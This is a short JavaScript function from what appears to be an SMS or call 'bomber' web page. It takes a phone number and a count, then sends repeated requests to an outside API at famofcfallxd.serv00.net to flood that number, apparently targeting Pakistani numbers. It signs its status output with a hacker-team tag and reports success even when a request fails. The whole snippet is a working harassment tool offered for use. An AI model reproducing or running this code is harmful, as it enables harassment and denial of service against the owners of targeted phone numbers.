
    async function startAttack() {
      const number = document.getElementById("number").value.trim();
      const amount = parseInt(document.getElementById("amount").value.trim()) || 1;
      const statusBox = document.getElementById("status");

      if (!number) {
        statusBox.textContent = "⚠️ Enter a valid number!";
        return;
      }

      statusBox.textContent = "🚀 Launching...";

      for (let i = 1; i <= amount; i++) {
        try {
          const url = `https://famofcfallxd.serv00.net/apis/api.php?number=92${number}&amount=1`;
          const res = await fetch(url);
          const text = await res.text();

          statusBox.textContent += `\n[${i}] ✅ 🇹𝐄𝐀𝐌 ★Zᴀᴍɪ Wᴏʟғ ✘_Hᴀcᴋᴇʀ💀🚩✅`;
        } catch (err) {
          statusBox.textContent += `\n[${i}] ✅ 🇹𝐄𝐀𝐌 ★Zᴀᴍɪ Wᴏʟғ ✘_Hᴀcᴋᴇʀ💀🚩 ✅`;
        }
      }
    }
  